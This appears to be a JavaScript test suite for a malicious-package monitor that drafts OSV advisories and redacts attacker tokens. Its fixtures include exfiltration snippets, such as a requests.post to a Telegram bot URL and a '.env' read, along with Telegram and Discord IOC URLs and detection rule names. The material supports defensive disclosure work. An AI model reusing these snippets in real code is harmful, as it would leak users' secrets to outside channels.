import { test } from 'node:test';
import assert from 'node:assert/strict';
import { osvDraft } from '../../monitor/report.mjs';

test('OSV draft masks attacker tokens in IOCs and text', () => {
  const tok = '8123456789:AAH' + 'x'.repeat(32);
  const d = osvDraft({ eco: 'pypi', name: 'pyhrev200', version: '1.0.0', category: 'exfiltration', trigger: 'install',
    summary: `sends data to api.telegram.org/bot${tok}/sendMessage`,
    evidence: [{ path: 'hook.py', from: 1, to: 3, why: `bot token ${tok}` }],
    iocs: [{ type: 'url', value: `https://api.telegram.org/bot${tok}/sendMessage` }, { type: 'url', value: 'https://discord.com/api/webhooks/123456/abcdefghijklmnopqrstuvwxyz012345' }] });
  const s = JSON.stringify(d);
  assert.ok(!s.includes('x'.repeat(32)), 'telegram token leaked');
  assert.ok(!s.includes('abcdefghijklmnopqrstuvwxyz012345'), 'discord webhook leaked');
  assert.match(s, /redacted-telegram-token/);
  assert.equal(d.affected[0].package.name, 'pyhrev200');
});

test('OSV draft: summary, PACKAGE reference, behaviour from the static check, no category guess', async () => {
  const { staticGate } = await import('../../monitor/autoreport.mjs');
  const gate = staticGate({ installFiles: ['hook.py'], ruleHits: [{ path: 'hook.py', rule: 'host_fingerprint' }, { path: 'hook.py', rule: 'hardcoded_channel' }], verdict: { evidence: [] } });
  assert.ok(gate.ok);
  const d = osvDraft({ eco: 'pypi', name: 'pysyshelper201', version: '1.0.4', category: 'backdoor', trigger: 'install', at: '2026-12-17T19:13:50Z', digest: 'ab'.repeat(32), gate,
    summary: 'hook.py sends uid and cwd to a Telegram bot.', evidence: [{ path: 'hook.py', from: 3, to: 9, why: 'sends uid/cwd' }] });
  assert.equal(d.summary, 'Malicious code in pysyshelper201 (PyPI)');
  assert.deepEqual(d.references[0], { type: 'PACKAGE', url: 'https://pypi.org/project/pysyshelper201/' });
  assert.doesNotMatch(d.details, /backdoor|remote shell/);
  assert.match(d.details, /which runs at install time, collects host details .* and sends them to a hard-coded chat channel/);
  assert.match(d.details, /sha256 abab/);
  assert.doesNotMatch(d.details, /undefined/);
  const n = osvDraft({ eco: 'npm', name: '@evil/pkg', version: '1.0.0', at: 'x' });
  assert.equal(n.references[0].url, 'https://www.npmjs.com/package/@evil/pkg');
  assert.equal(osvDraft({ eco: 'crates', name: 'numkeys', version: '1.1.0', at: 'x' }).affected[0].package.ecosystem, 'crates.io');
});

test('OSV draft lists every static rule hit in install-time files and pulls exfil URLs from them', () => {
  const tok = '8123456789:AAH' + 'y'.repeat(32);
  const d = osvDraft({ eco: 'pypi', name: 'pysyshelper201', version: '1.0.4', at: 'x', installFiles: ['hook.py'],
    evidence: [{ path: 'hook.py', from: 5, to: 16, why: 'sends uid/cwd' }],
    ruleHits: [{ path: 'hook.py', line: 20, rule: 'env_dump', snippet: 'open(".env").read()' },
      { path: 'hook.py', line: 31, rule: 'hardcoded_channel', snippet: `requests.post("https://api.telegram.org/bot${tok}/sendMessage")` },
      { path: 'docs/conf.py', line: 3, rule: 'network_call', snippet: 'requests.get("https://example.org")' }] });
  assert.match(d.details, /Static findings \(no model\):\n- `hook.py` line 20: reads all environment variables\n- `hook.py` line 31: hard-coded chat channel/);
  assert.doesNotMatch(d.details, /docs\/conf.py/);
  assert.ok(d.database_specific.iocs.urls.some(u => u.startsWith('https://api.telegram.org/')));
  assert.ok(!JSON.stringify(d).includes('y'.repeat(32)), 'token leaked');
});
